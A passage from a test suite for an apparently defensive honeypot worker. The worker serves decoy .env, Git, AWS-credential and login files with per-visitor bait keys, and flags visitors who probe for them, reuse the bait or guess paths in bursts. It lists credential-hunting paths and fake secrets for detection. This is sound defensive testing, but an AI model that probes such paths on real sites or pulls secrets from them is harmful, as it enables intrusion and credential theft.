r = await call(env, '/.git/refs/remotes/origin/main', '34.0.0.6');
ok('remote branch file names the same commit', (await r.text()).trim() === commit);
r = await call(env, '/.git/refs/heads/main', '34.0.0.7');
ok('commit id is the same on every request', (await r.text()).trim() === commit);
for (const p of ['/.git/refs/heads/main', '/.git/packed-refs', '/.git/logs/HEAD']) {
  r = await call(env, p, '34.0.1.' + p.length);
  text = await r.text();
  ok(p + ' carries no bait key and no secret', !/dg_live_|test-secret|AKIA/.test(text));
}
const other = mk('block');
other.HONEY_SECRET = 'another-site';
r = await call(other, '/.git/refs/heads/main', '34.0.0.1');
ok('another site (another secret) shows another commit id', (await r.text()).trim() !== commit);
originCalls = 0;
r = await call(env, '/.git/packed-refs', '9.9.9.9');
ok('allowlisted scanner reaches the origin for /.git/packed-refs', r.status === 404 && originCalls === 1);
env = mk('shadow');
r = await call(env, '/.git/logs/HEAD', '34.0.2.1');
ok('shadow mode: Git log decoy recorded, visitor not blocked',
  r.status === 200 && env.store.has('block:34.0.2.1') && (await call(env, '/pricing', '34.0.2.1')).status === 200);
env = mk('block');
env.GUARD.put = async () => { throw new Error('kv down'); };
r = await call(env, '/.git/refs/heads/main', '34.0.3.1');
ok('Git branch decoy still answers when KV writes fail', r.status === 200 && /^[a-f0-9]{40}\n$/.test(await r.text()));
env = mk('block');
delete env.HONEY_SECRET;
ok('missing secret: Git decoy path falls through to origin, no 500', (await call(env, '/.git/packed-refs', '34.0.4.1')).status === 404);

// The small files every cloned repository has: description, info/exclude, the remote's HEAD
env = mk('block');
before2 = env.puts;
r = await call(env, '/.git/description', '34.1.0.1');
text = await r.text();
ok('/.git/description answers with the text every new repository has',
  r.status === 200 && text === "Unnamed repository; edit this file 'description' to name the repository.\n");
ok('description decoy flags the visitor', (await call(env, '/pricing', '34.1.0.1')).status === 403);
ok('description decoy stores no bait record (one write)', env.puts - before2 === 1 &&
  ![...env.store.keys()].some(k => k.startsWith('bait:')));
r = await call(env, '/.git/info/exclude', '34.1.0.2');
text = await r.text();
ok('/.git/info/exclude answers with comment lines only',
  r.status === 200 && text.endsWith('\n') && text.trim().split('\n').every(l => l.startsWith('#')));
ok('exclude decoy flags the visitor', (await call(env, '/pricing', '34.1.0.2')).status === 403);
r = await call(env, '/.git/refs/remotes/origin/HEAD', '34.1.0.3');
text = await r.text();
ok('/.git/refs/remotes/origin/HEAD points at the branch the other decoys name',
  r.status === 200 && text === 'ref: refs/remotes/origin/main\n' &&
  (await (await call(env, '/.git/packed-refs', '34.1.0.4')).text()).includes(' ' + text.slice(5).trim()));
ok('remote HEAD decoy flags the visitor', (await call(env, '/pricing', '34.1.0.3')).status === 403);
for (const p of ['/.git/description', '/.git/info/exclude', '/.git/refs/remotes/origin/HEAD']) {
  r = await call(env, p, '34.1.1.' + p.length);
  ok(p + ' is served as a dated plain-text file', (r.headers.get('content-type') || '').startsWith('text/plain') &&
    !!r.headers.get('last-modified'));
  ok(p + ' carries no bait key and no secret', !/dg_live_|test-secret|AKIA/.test(await r.text()));
}
const other2 = mk('block');
other2.HONEY_SECRET = 'another-site';
ok('description and exclude read the same on every install, as in real repositories',
  (await (await call(other2, '/.git/description', '34.1.2.1')).text()) === (await (await call(env, '/.git/description', '34.1.2.1')).text()) &&
  (await (await call(other2, '/.git/info/exclude', '34.1.2.2')).text()) === (await (await call(env, '/.git/info/exclude', '34.1.2.2')).text()));
originCalls = 0;
r = await call(env, '/.git/description', '9.9.9.9');
ok('allowlisted scanner reaches the origin for /.git/description', r.status === 404 && originCalls === 1);
env = mk('shadow');
r = await call(env, '/.git/info/exclude', '34.1.3.1');
ok('shadow mode: exclude decoy recorded, visitor not blocked',
  r.status === 200 && env.store.has('block:34.1.3.1') && (await call(env, '/pricing', '34.1.3.1')).status === 200);
env = mk('block');
env.GUARD.put = async () => { throw new Error('kv down'); };
ok('description decoy still answers when KV writes fail', (await call(env, '/.git/description', '34.1.4.1')).status === 200);
env = mk('block');
delete env.HONEY_SECRET;
ok('missing secret: the new Git decoy paths fall through to origin, no 500',
  (await call(env, '/.git/description', '34.1.5.1')).status === 404 && (await call(env, '/.git/refs/remotes/origin/HEAD', '34.1.5.2')).status === 404);

// The frameworks' default names for what they create: "artex" or "artx", a number, a role
env = mk('block');
for (const n of [1, 2, 3]) await call(env, '/pricing', '35.0.0.1', { headers: { 'user-agent': 'artx26554-capture' } });
ok('user-agent in the "artx<number>-role" form counts as a self-named tool', (await call(env, '/', '35.0.0.1')).status === 403);
for (const p of ['/api/users/artex-i8831-verify', '/files/artx-8478-check.txt', '/api/keys?name=artex_i7774_apiprobe']) await call(env, p, '35.0.0.2');
ok('three missed URLs carrying the default naming flag a visitor', (await call(env, '/', '35.0.0.2')).status === 403);
ok('the reason names a self-named tool', JSON.parse(env.store.get('block:35.0.0.2')).reason.includes('self-named attack tool'));
originOverride = p => p.startsWith('/shop/') ? new Response('ok', { status: 200 }) : null;
for (const p of ['/shop/artex-2000-paint', '/shop/artex-2000-primer', '/shop/artex-3000-filler', '/shop/artex-4000-sealer']) await call(env, p, '35.0.0.3');
originOverride = null;
ok('a real page with such a name (a shop selling "Artex 2000") is not a strike', (await call(env, '/', '35.0.0.3')).status === 200);
for (const p of ['/cartex-2000-x', '/artexhibition-2026', '/artex-news', '/smartx-12-a']) await call(env, p, '35.0.0.4');
ok('look-alike words on missing pages are not strikes', (await call(env, '/', '35.0.0.4')).status === 200);
await call(env, '/api/users/artex-i8831-verify', '35.0.0.5');
await call(env, '/api/users/artex-i8831-verify', '35.0.0.5');
ok('two such requests stay under the limit', (await call(env, '/', '35.0.0.5')).status === 200);

// Structured logs: one JSON object per line with the same leading fields
env = mk('block');
logged.length = 0;
await call(env, '/.env', '36.0.0.1');
let line = logged.find(l => l.event === 'flag');
ok('a flag is logged with app, event and time first',
  !!line && Object.keys(line).slice(0, 3).join() === 'app,event,time' && line.app === 'astopper01');
ok('the flag line keeps visitor, reason, severity and mode', line.visitor === '36.0.0.1' && line.reason === 'opened decoy' && line.severity === 'MEDIUM' && line.mode === 'block');
env = mk('block');
env.GUARD.get = async () => { throw new Error('KV down'); };
logged.length = 0;
await call(env, '/pricing', '36.0.0.2');
line = logged.find(l => l.event === 'error');
ok('a fail-open error is logged in the same shape', !!line && line.app === 'astopper01' && line.severity === 'ERROR' && !Number.isNaN(Date.parse(line.time)));
env = mk('block');
env.KV_WRITES_PER_MINUTE = '1';
logged.length = 0;
await call(env, '/.env', '36.0.0.3');
ok('the write-budget warning is logged in the same shape', logged.some(l => l.event === 'budget' && l.app === 'astopper01' && l.severity === 'WARN'));
ok('no log line carries the secret or a bait value', !logged.some(l => /test-secret|dg_live_/.test(JSON.stringify(l))));

// Daily summary
const hooks = [];
const withHook = async (fn) => {
  const real = globalThis.fetch;
  globalThis.fetch = async (req, init) => {
    if (String(req.url || req).startsWith('https://hook.test')) { hooks.push(JSON.parse(init.body)); return new Response('ok'); }
    return real(req, init);
  };
  try { return await fn(); } finally { globalThis.fetch = real; }
};
const today = new Date().toISOString().slice(0, 10);
const tomorrow = { scheduledTime: Date.now() + 86400000 }; // the run that reports on today
env = mk('shadow');
env.DAILY_SUMMARY = 'on';
env.IDENTITY = 'off';
env.ALERT_WEBHOOK = 'https://hook.test/x';
env.puts = 0;
await callCf(env, '/.git/HEAD', '37.0.0.1', { asn: 64500, country: 'NL' });
ok('a flag leaves one day marker: one more KV write', env.puts === 2 && env.store.has(`seen:${today}:37.0.0.1`));
ok('the marker holds kind, severity, network and country, and no address beyond its key',
  JSON.stringify(env.meta.get(`seen:${today}:37.0.0.1`)) === JSON.stringify({ k: 'decoy opened', s: 'MEDIUM', a: 64500, c: 'NL' }));
r = await callCf(env, '/.env', '37.0.0.2', { asn: 64500, country: 'NL' });
const key2 = /dg_live_[a-f0-9]{32}/.exec(await r.text())[0];
await callCf(env, '/pricing', '37.0.0.3', { asn: 64501, country: 'DE' }, { 'x-api-key': key2 });
for (const p of ['/.svn/entries', '/db.sql', '/phpmyadmin']) await callCf(env, p, '37.0.0.4', { asn: 64502, country: 'US' });
env.store.set('seen:2000-01-01:9.9.9.1', '1'); // another day: must not be counted
hooks.length = 0; logged.length = 0;
const putsBefore = env.puts;
await withHook(async () => (await workerFor(env)).scheduled(tomorrow, env, ctx));
let sum = logged.find(l => l.event === 'summary');
ok('summary counts the day\'s flagged visitors', !!sum && sum.day === today && sum.flagged === 4 && sum.complete === true);
ok('summary splits by severity', sum.bySeverity.MEDIUM === 3 && sum.bySeverity.HIGH === 1);
ok('summary splits by kind', sum.byKind['decoy opened'] === 2 && sum.byKind['bait used'] === 1 && sum.byKind.strikes === 1);
ok('summary lists the top networks and countries, biggest first',
  JSON.stringify(sum.topNetworks[0]) === '["AS64500",2]' && JSON.stringify(sum.topCountries[0]) === '["NL",2]');
ok('summary goes to the webhook once, as text plus the same fields', hooks.length === 1 && hooks[0].flagged === 4 &&
  hooks[0].text.includes(`daily summary for ${today}: 4 visitors flagged as suspicious automation`));
ok('summary text never says "AI"', !/\bAI\b/.test(hooks[0].text));
ok('summary text names no visitor address', !/37\.0\.0\./.test(JSON.stringify(hooks[0])));
ok('summary costs one list and no KV write', env.lists === 1 && env.puts === putsBefore);
env.pageSize = 3;
env.lists = 0; logged.length = 0;
await withHook(async () => (await workerFor(env)).scheduled(tomorrow, env, ctx));
ok('summary follows the list cursor over several pages', logged.find(l => l.event === 'summary').flagged === 4 && env.lists === 2);
env.pageSize = 1000;
for (let i = 0; i < 5200; i++) env.store.set(`seen:${today}:10.${i >> 8}.${i & 255}.1`, '1');
logged.length = 0; hooks.length = 0;
await withHook(async () => (await workerFor(env)).scheduled(tomorrow, env, ctx));
sum = logged.find(l => l.event === 'summary');
ok('summary stops after 5,000 markers and says the count is a minimum',
  sum.flagged === 5000 && sum.complete === false && hooks[0].text.includes('5000 or more visitors'));
hooks.length = 0; logged.length = 0;
await withHook(async () => (await workerFor(env)).scheduled({ scheduledTime: Date.parse('2001-01-02T00:10:00Z') }, env, ctx));
ok('a day with no flags gives a short "no visitor flagged" summary', hooks.length === 1 && hooks[0].flagged === 0 &&
  hooks[0].day === '2001-01-01' && hooks[0].text.includes('no visitor flagged'));
env = mk('shadow');
env.DAILY_SUMMARY = 'on';
logged.length = 0; hooks.length = 0;
await withHook(async () => (await workerFor(env)).scheduled(tomorrow, env, ctx));
ok('without a webhook the summary is logged only', logged.some(l => l.event === 'summary') && hooks.length === 0);
env = mk('shadow'); // DAILY_SUMMARY is "off" here
env.ALERT_WEBHOOK = 'https://hook.test/x';
env.puts = 0; hooks.length = 0; logged.length = 0;
await withHook(async () => { await call(env, '/.git/HEAD', '37.0.1.1'); await (await workerFor(env)).scheduled(tomorrow, env, ctx); });
ok('DAILY_SUMMARY off: no marker written, no summary sent',
  env.puts === 1 && ![...env.store.keys()].some(k => k.startsWith('seen:')) && !logged.some(l => l.event === 'summary') && hooks.length === 1);
env = mk('block');
env.DAILY_SUMMARY = 'on';
env.GUARD.list = async () => { throw new Error('KV down'); };
logged.length = 0;
let threw = false;
try { await (await workerFor(env)).scheduled(tomorrow, env, ctx); } catch { threw = true; }
ok('summary fails quietly when KV is down', !threw && logged.some(l => l.event === 'error' && l.where === 'summary'));
env = mk('block');
env.DAILY_SUMMARY = 'on';
env.KV_WRITES_PER_MINUTE = '2'; // marker writes stop at half the budget
Date.now = () => realNow() + 7 * 60000; // a minute in which nothing has been written yet
r = await call(env, '/.git/HEAD', '37.0.2.1');
Date.now = realNow;
ok('low write budget: the flag is stored, the marker is the write that is dropped',
  r.status === 200 && env.store.has('block:37.0.2.1') && !env.store.has(`seen:${today}:37.0.2.1`));
ok('and the visitor is still blocked', (await call(env, '/pricing', '37.0.2.1')).status === 403);
env = mk('block');
env.DAILY_SUMMARY = 'on';
env.GUARD.put = async () => { throw new Error('kv down'); };
ok('marker write failure does not break the decoy answer', (await call(env, '/.git/HEAD', '37.0.3.1')).status === 200);

// Sensitive routes named by the owner (SENSITIVE_PATHS)
const statusFor = map => p => (p in map ? new Response('x', { status: map[p] }) : null);
env = mk('block');
originOverride = statusFor({ '/api/users': 403, '/api/export': 401, '/admin/api/keys': 403 });
for (let i = 0; i < 4; i++) await call(env, '/api/users', '38.0.0.1');
ok('SENSITIVE_PATHS empty: refusals on ordinary routes are not strikes', (await call(env, '/', '38.0.0.1')).status === 200);
env = mk('block');
env.SENSITIVE_PATHS = '/api/users, /API/Export/ ,/admin/api/*';
await call(env, '/api/users', '38.0.1.1');
await call(env, '/api/export', '38.0.1.1');
ok('two refusals on sensitive routes do not flag yet', (await call(env, '/', '38.0.1.1')).status === 200);
await call(env, '/admin/api/keys', '38.0.1.1');
ok('three refusals on sensitive routes flag (exact, case and slash, prefix)', (await call(env, '/', '38.0.1.1')).status === 403);
ok('the flag names the sensitive route', JSON.parse(env.store.get('block:38.0.1.1')).reason.includes('route marked sensitive'));
originOverride = statusFor({ '/api/users': 200, '/api/usersx': 403, '/admin/apiary': 403, '/admin/api': 403 });
for (let i = 0; i < 4; i++) await call(env, '/api/users', '38.0.2.1');
ok('a sensitive route that answers 200 is no strike', (await call(env, '/', '38.0.2.1')).status === 200);
for (let i = 0; i < 4; i++) { await call(env, '/api/usersx', '38.0.3.1'); await call(env, '/admin/apiary', '38.0.3.1'); }
ok('look-alike paths outside the list are not sensitive', (await call(env, '/', '38.0.3.1')).status === 200);
for (let i = 0; i < 3; i++) await call(env, '/admin/api', '38.0.4.1');
ok('a prefix entry covers the path itself', (await call(env, '/', '38.0.4.1')).status === 403);
env = mk('block');
env.SENSITIVE_PATHS = '/*,/,<bad>,/ok path,/api/users';
originOverride = statusFor({ '/staffroom': 403, '/api/users': 403 });
for (let i = 0; i < 4; i++) await call(env, '/staffroom', '38.0.5.1');
ok('"/*" and malformed entries are ignored, not treated as everything', (await call(env, '/', '38.0.5.1')).status === 200);
for (let i = 0; i < 3; i++) await call(env, '/api/users', '38.0.5.2');
ok('valid entries next to bad ones still work', (await call(env, '/', '38.0.5.2')).status === 403);

// Changed retry after an error on a sensitive route (slow agents, no burst)
env = mk('block');
env.SENSITIVE_PATHS = '/api/run,/api/export';
env.STRIKE_LIMIT = '1';
let runStatus = 502;
originOverride = p => (p === '/api/run' || p === '/api/export' ? new Response('x', { status: runStatus }) : null);
const post = (ip, text, path = '/api/run') => call(env, path, ip, { method: 'POST', body: text, headers: { 'content-length': String(text.length) } });
await post('38.1.0.1', 'cmd=a');
await post('38.1.0.1', 'cmd=a');
ok('the same request repeated after an error is no strike', (await call(env, '/', '38.1.0.1')).status === 200);
runStatus = 200;
await post('38.1.0.1', 'cmd=abcdef');
ok('a changed request after an error on a sensitive route is a strike', (await call(env, '/', '38.1.0.1')).status === 403);
ok('and the flag says so', JSON.parse(env.store.get('block:38.1.0.1')).reason.includes('changed retry'));
await post('38.1.1.1', 'cmd=a');
await post('38.1.1.1', 'cmd=abcdef');
ok('a changed request after a success is no strike', (await call(env, '/', '38.1.1.1')).status === 200);
env.STRIKE_LIMIT = '2';
runStatus = 400;
await post('38.1.2.1', 'a'); await post('38.1.2.1', 'ab'); await post('38.1.2.1', 'abc'); await post('38.1.2.1', 'abcd');
ok('several corrections on one route within ten minutes count once', (await call(env, '/', '38.1.2.1')).status === 200);
await post('38.1.2.1', 'a', '/api/export'); await post('38.1.2.1', 'ab', '/api/export');
ok('a changed retry on a second sensitive route is a second strike', (await call(env, '/', '38.1.2.1')).status === 403);
await post('38.1.3.1', 'a'); await post('38.1.3.1', 'ab');
ok('one changed retry is one strike', !env.store.has('block:38.1.3.1') && env.store.get('strikes:38.1.3.1') === '1');
Date.now = () => realNow() + 11 * 60000;
await post('38.1.3.1', 'abc'); await post('38.1.3.1', 'abcd');
Date.now = realNow;
// (The test store never expires the first strike, so the second one reaches the limit of 2.)
ok('after ten minutes a changed retry on the same route counts again', env.store.has('block:38.1.3.1'));
env = mk('block');
env.STRIKE_LIMIT = '1';
originOverride = p => (p === '/api/run' ? new Response('x', { status: 400 }) : null);
await post('38.1.4.1', 'a'); await post('38.1.4.1', 'ab');
ok('changed retries are not counted when SENSITIVE_PATHS is empty', (await call(env, '/', '38.1.4.1')).status === 200);
env.SENSITIVE_PATHS = '/api/run';
env.puts = 0;
await post('38.1.5.1', 'a');
ok('remembering the last request costs no KV write', env.puts === 0);
originOverride = null;

// Per-site filler values in the decoys
{
  const read = async (secret, path, ip) => {
    const e = mk('shadow'); e.HONEY_SECRET = secret;
    return (await call(e, path, ip)).text();
  };
  const envA = await read('site-a-secret', '/.env', '39.1.1.1');
  const envA2 = await read('site-a-secret', '/.env', '39.1.1.2');
  const envB = await read('site-b-secret', '/.env', '39.1.1.3');
  const host = t => /^DB_HOST=(.+)$/m.exec(t)?.[1];
  const dbUser = t => /^DB_USER=(.+)$/m.exec(t)?.[1];
  ok('decoy database address is a private 10.x address',
    /^10\.\d{1,3}\.\d{1,3}\.\d{1,3}$/.test(host(envA)) && host(envA).split('.').every(n => +n <= 255) &&
    +host(envA).split('.')[3] >= 2 && +host(envA).split('.')[3] <= 251);
  ok('filler values are the same for every visitor of one site',
    host(envA) === host(envA2) && dbUser(envA) === dbUser(envA2));
  ok('filler values differ between sites', host(envA) !== host(envB));
  ok('bait in the decoy still differs per visitor',
    /API_SECRET_KEY=(.+)/.exec(envA)[1] !== /API_SECRET_KEY=(.+)/.exec(envA2)[1]);
  const gitA = await read('site-a-secret', '/.git/config', '39.1.2.1');
  const logA = await read('site-a-secret', '/.git/logs/HEAD', '39.1.2.2');
  const gitB = await read('site-b-secret', '/.git/config', '39.1.2.3');
  const remote = /url = https:\/\/([a-z_]+):dg_live_[a-f0-9]{32}@([a-z.]+)\/([a-z]+)\.git/.exec(gitA);
  ok('decoy Git remote has a user, a key and a host', !!remote);
  ok('decoy Git host ends in .internal, so it can never be a real machine',
    /^[a-z]+\.[a-z]+\.internal$/.test(remote[2]));
  ok('Git config and Git log name the same host, user and repository',
    logA.includes(` ${remote[1]} <${remote[1]}@${remote[2]}> `) &&
    logA.includes(`clone: from https://${remote[2]}/${remote[3]}.git`));
  ok('Git host differs between sites',
    /@([a-z.]+)\//.exec(gitB)[1] !== remote[2] || /https:\/\/([a-z_]+):/.exec(gitB)[1] !== remote[1]);
  ok('no decoy carries the old fixed strings',
    ![envA, envB, gitA, logA, gitB].some(t => /10\.0\.3\.12|internal\.example/.test(t)));
  const before = (await read('test-secret', '/.env', '39.1.3.1'));
  ok('default test site also gets filler values', !!host(before) && !!dbUser(before));
}

// Path-guessing bursts
{
  const many = async (e, ip, from, to, prefix = '/page-') => {
    for (let i = from; i < to; i++) await call(e, prefix + i, ip);
  };
  let e = mk('block');
  await many(e, '40.1.1.1', 0, 49);
  ok('49 different missing pages in a minute do not flag', !e.store.has('block:40.1.1.1'));
  ok('counting a burst costs no KV write', e.puts === 0);

  e = mk('block');
  await many(e, '40.1.2.1', 0, 50);
  ok('50 different missing pages in a minute flag the visitor', (await call(e, '/pricing', '40.1.2.1')).status === 403);
  ok('the flag says path guessing, with the numbers',
    /^path guessing: 50 different paths in under a minute, 50 refused or missing$/.test(JSON.parse(e.store.get('block:40.1.2.1')).reason));
  ok('another visitor is not affected by the burst', (await call(e, '/pricing', '40.1.2.2')).status === 200);

  e = mk('block');
  for (let i = 0; i < 80; i++) await call(e, '/same-missing-page', '40.1.3.1');
  ok('the same missing page asked for 80 times is not a burst', (await call(e, '/', '40.1.3.1')).status === 200);

  e = mk('block');
  originOverride = p => p.startsWith('/shop/') ? new Response('ok') : null;
  await many(e, '40.1.4.1', 0, 60, '/shop/item-');
  ok('60 different pages that exist do not flag', (await call(e, '/', '40.1.4.1')).status === 200);
  await many(e, '40.1.4.2', 0, 11, '/shop/item-');
  await many(e, '40.1.4.2', 0, 39);
  ok('39 misses in 50 paths stay under four in five', !e.store.has('block:40.1.4.2'));
  await many(e, '40.1.4.2', 100, 149);
  ok('a burst that was let go starts a fresh count', !e.store.has('block:40.1.4.2'));
  await many(e, '40.1.4.2', 149, 150);
  ok('and the next full burst of misses flags', e.store.has('block:40.1.4.2'));
  await many(e, '40.1.4.3', 0, 10, '/shop/item-');
  await many(e, '40.1.4.3', 0, 40);
  ok('40 misses in 50 paths are four in five and flag', (await call(e, '/', '40.1.4.3')).status === 403);
  originOverride = p => p.startsWith('/busy/') ? new Response('slow down', { status: 429 }) : null;
  await many(e, '40.1.4.4', 0, 60, '/busy/');
  ok('rate-limit answers are not counted as misses', (await call(e, '/', '40.1.4.4')).status === 200);
  originOverride = p => p.startsWith('/members/') ? new Response('no', { status: 401 }) : null;
  await many(e, '40.1.4.5', 0, 50, '/members/');
  ok('refusals count like missing pages', (await call(e, '/', '40.1.4.5')).status === 403);
  originOverride = null;

  e = mk('block');
  const base = Date.now();
  Date.now = () => base;
  await many(e, '40.1.5.1', 0, 30);
  Date.now = () => base + 61000;
  await many(e, '40.1.5.1', 30, 60);
  ok('60 missing pages spread over more than a minute do not flag', (await call(e, '/', '40.1.5.1')).status === 200);
  Date.now = realNow;

  e = mk('block'); e.BURST_PATHS = '0';
  await many(e, '40.1.6.1', 0, 120);
  ok('BURST_PATHS = "0" switches the check off', (await call(e, '/', '40.1.6.1')).status === 200);
  e = mk('block'); e.BURST_PATHS = '3';
  await many(e, '40.1.6.2', 0, 9);
  ok('a BURST_PATHS value under 10 is ignored rather than flagging people', (await call(e, '/', '40.1.6.2')).status === 200);
  e = mk('block'); e.BURST_PATHS = '20';
  await many(e, '40.1.6.3', 0, 20);
  ok('BURST_PATHS sets the size of the burst', (await call(e, '/', '40.1.6.3')).status === 403);

  e = mk('block');
  await many(e, '9.9.9.9', 0, 120);
  ok('an allowlisted address is never flagged for a burst', (await call(e, '/pricing', '9.9.9.9')).status === 200 && !e.store.has('block:9.9.9.9'));

  e = mk('shadow');
  await many(e, '40.1.7.1', 0, 50);
  ok('shadow mode records a burst but does not block',
    (await call(e, '/pricing', '40.1.7.1')).status === 200 && e.store.has('block:40.1.7.1'));

  e = mk('block');
  await many(e, '2001:db8:40:1:aaaa::1', 0, 25);
  await many(e, '2001:db8:40:1:bbbb::2', 25, 50);
  ok('a burst split over addresses in one IPv6 /64 is counted together', (await call(e, '/', '2001:db8:40:1:cccc::3')).status === 403);

  e = mk('shadow'); e.DAILY_SUMMARY = 'on';
  await many(e, '40.1.8.1', 0, 50);
  logged.length = 0;
  await (await workerFor(e)).scheduled({ scheduledTime: Date.now() + 86400000 }, e, ctx);
  const sum = logged.find(l => l.event === 'summary');
  ok('the daily summary counts a burst under its own kind', !!sum && JSON.stringify(sum).includes('path guessing'));
}

// Decoys answer the same way twice; the sign-in decoy is worded per site
{
  const key = t => /API_SECRET_KEY=(dg_live_[a-f0-9]{32})/.exec(t)?.[1];
  let e = mk('shadow');
  const first = await (await call(e, '/.env', '41.1.1.1')).text();
  const puts = e.puts;
  originCalls = 0;
  let again = await call(e, '/.env', '41.1.1.1');
  const second = await again.text();
  ok('shadow mode: the same visitor gets the same decoy, byte for byte, the second time',
    again.status === 200 && second === first && !!key(first));
  ok('the repeat is answered by the guard, not passed to the site', originCalls === 0);
  ok('the repeat costs no KV write', e.puts === puts);
  ok('a flagged visitor still reaches real pages in shadow mode', (await call(e, '/pricing', '41.1.1.1')).status === 200);
  const aws = await (await call(e, '/.aws/credentials', '41.1.1.1')).text();
  const cloud = /aws_secret_access_key = (\S{40})/.exec(aws)?.[1];
  ok('another decoy shows the same visitor the same cloud secret as the first one',
    !!cloud && first.includes('OPENAI_API_KEY=sk-proj-' + cloud));
  ok('a different visitor gets different bait', key(await (await call(e, '/.env', '41.1.1.2')).text()) !== key(first));
  const v6a = await (await call(e, '/.env', '2001:db8:41:1:aaaa::1')).text();
  const v6b = await (await call(e, '/.env', '2001:db8:41:1:bbbb::2')).text();
  ok('addresses in one IPv6 /64 see the same decoy', v6a === v6b);
  const other = mk('shadow'); other.HONEY_SECRET = 'another-secret';
  ok('the same visitor gets different bait on a site with another secret',
    key(await (await call(other, '/.env', '41.1.1.1')).text()) !== key(first));
  let r2 = await call(e, '/pricing', '41.1.2.1', { headers: { 'x-api-key': key(first) } });
  ok('bait that is the same on every request is still caught when used, and names the first prober',
    r2.status === 401 && JSON.parse(e.store.get('block:41.1.2.1')).reason.includes('41.1.1.1'));

  // Flagged for strikes first, decoy opened afterwards: the bait must still be on record.
  e = mk('shadow');
  for (const p of ['/.svn/entries', '/db.sql', '/phpmyadmin']) await call(e, p, '41.1.3.1');
  ok('visitor flagged by strikes, no bait on record yet',
    e.store.has('block:41.1.3.1') && ![...e.store.keys()].some(k => k.startsWith('bait:')));
  const late = await (await call(e, '/.env', '41.1.3.1')).text();
  ok('shadow mode: an already flagged visitor who then opens a decoy gets bait, and it is recorded',
    !!key(late) && [...e.store.entries()].some(([k, v]) => k.startsWith('bait:') && v === '41.1.3.1'));
  r2 = await call(e, '/pricing', '41.1.3.2', { headers: { 'x-api-key': key(late) } });
  ok('that bait is traced back to the visitor', JSON.parse(e.store.get('block:41.1.3.2')).reason.includes('41.1.3.1'));
  const head1 = await (await call(e, '/.git/HEAD', '41.1.3.1')).text();
  ok('shadow mode: a no-bait decoy also keeps answering a flagged visitor', head1 === 'ref: refs/heads/main\n');
  const honey1 = await call(e, '/internal/admin', '41.1.3.1');
  ok('shadow mode: a honey path keeps answering a flagged visitor', honey1.status === 200);

  e = mk('block');
  await call(e, '/.env', '41.1.4.1');
  ok('block mode is unchanged: a flagged visitor gets 403 on the decoy too', (await call(e, '/.env', '41.1.4.1')).status === 403);
  ok('an allowlisted address still never sees a decoy', (await call(mk('shadow'), '/.env', '9.9.9.9')).status === 404);

  // KV down while a flagged visitor repeats a decoy at another instance: fail open.
  e = mk('shadow');
  await call(e, '/.env', '41.1.5.1');
  e.worker = null;
  e.GUARD.get = async () => { throw new Error('kv down'); };
  ok('KV failure on a repeated decoy request fails open', (await call(e, '/.env', '41.1.5.1')).status === 404);

  // Sign-in decoy wording
  const page = async (secret, ip, path = '/admin/login') => {
    const x = mk('shadow'); x.HONEY_SECRET = secret;
    return (await call(x, path, ip)).text();
  };
  const strip = t => t.replace(/dg_live_[a-f0-9]{32}/g, 'K').replace(/[a-f0-9]{20}/g, 'P');
  const a1 = await page('site-a-secret', '41.2.1.1'), a2 = await page('site-a-secret', '41.2.1.2');
  ok('sign-in decoy is worded the same for every visitor of one site', strip(a1) === strip(a2) && a1 !== a2);
  const shape = /^<!doctype html><title>[A-Za-z ]+<\/title><form method="post"><input name="[a-z_]+"><input name="[a-z_]+" type="password"><button>[A-Za-z ]+<\/button><\/form><!-- [A-Za-z ]+: dg_live_[a-f0-9]{32} -->\n<!-- [a-z ]+: svc_deploy \/ [a-f0-9]{20} -->$/;
  ok('sign-in decoy is still a plain form with a key and a login left in comments', shape.test(a1));
  const wordings = new Set();
  for (let i = 0; i < 12; i++) wordings.add(strip(await page('secret-number-' + i, '41.2.2.1')));
  ok('sign-in decoy wording differs between sites', wordings.size >= 6);
  ok('sign-in decoy on a honey path uses the same wording', strip(await page('site-a-secret', '41.2.3.1', '/internal/admin')) === strip(a1));
}

// Block answer and delay (thirteenth run)
{
  const e403 = mk('block');
  await call(e403, '/.env', '51.1.1.1');
  let b = await call(e403, '/pricing', '51.1.1.1');
  ok('block mode answers 403 Forbidden when BLOCK_STATUS is not set', b.status === 403 && await b.text() === 'Forbidden');

  const e404 = mk('block'); e404.BLOCK_STATUS = '404';
  const first = await call(e404, '/.env', '51.1.2.1');
  const key = /dg_live_[a-f0-9]{32}/.exec(await first.text())[0];
  b = await call(e404, '/pricing', '51.1.2.1');
  ok('BLOCK_STATUS 404: a flagged visitor gets 404 Not Found on a real page', b.status === 404 && await b.text() === 'Not Found');
  ok('BLOCK_STATUS 404: a flagged visitor gets 404 on the decoy too', (await call(e404, '/.env', '51.1.2.1')).status === 404);
  b = await call(e404, '/pricing', '51.1.2.2', { headers: { 'x-api-key': key } });
  ok('BLOCK_STATUS 404: planted key from a new address gets 404 and is flagged', b.status === 404 && e404.store.has('block:51.1.2.2'));
  ok('BLOCK_STATUS 404: other visitors still reach the site', (await call(e404, '/pricing', '51.1.2.3')).status === 200);

  const e400 = mk('block'); e400.BLOCK_STATUS = ' 400 ';
  await call(e400, '/.env', '51.1.5.1');
  b = await call(e400, '/pricing', '51.1.5.1');
  ok('BLOCK_STATUS 400: a flagged visitor gets 400 on a real page', b.status === 400);
  ok('BLOCK_STATUS 400: the body is the plain status text and nothing more', await b.text() === 'Bad Request');
  ok('BLOCK_STATUS 400: a flagged visitor gets 400 on the decoy too', (await call(e400, '/.env', '51.1.5.1')).status === 400);
  ok('BLOCK_STATUS 400: the flag is stored as usual', e400.store.has('block:51.1.5.1'));
  ok('BLOCK_STATUS 400: other visitors still reach the site', (await call(e400, '/pricing', '51.1.5.3')).status === 200);
  const s400 = mk('shadow'); s400.BLOCK_STATUS = '400';
  await call(s400, '/.env', '51.1.6.1');
  ok('BLOCK_STATUS 400 changes nothing in shadow mode', (await call(s400, '/pricing', '51.1.6.1')).status === 200);
  for (const v of ['constructor', '__proto__', '500', '4000']) {
    const o = mk('block'); o.BLOCK_STATUS = v;
    await call(o, '/.env', '51.1.7.1');
    ok(`BLOCK_STATUS "${v}" falls back to 403`, (await call(o, '/pricing', '51.1.7.1')).status === 403);
  }
  const odd = mk('block'); odd.BLOCK_STATUS = '200';
  await call(odd, '/.env', '51.1.3.1');
  ok('an unknown BLOCK_STATUS falls back to 403', (await call(odd, '/pricing', '51.1.3.1')).status === 403);

  const sh = mk('shadow'); sh.BLOCK_STATUS = '404';
  await call(sh, '/.env', '51.1.4.1');
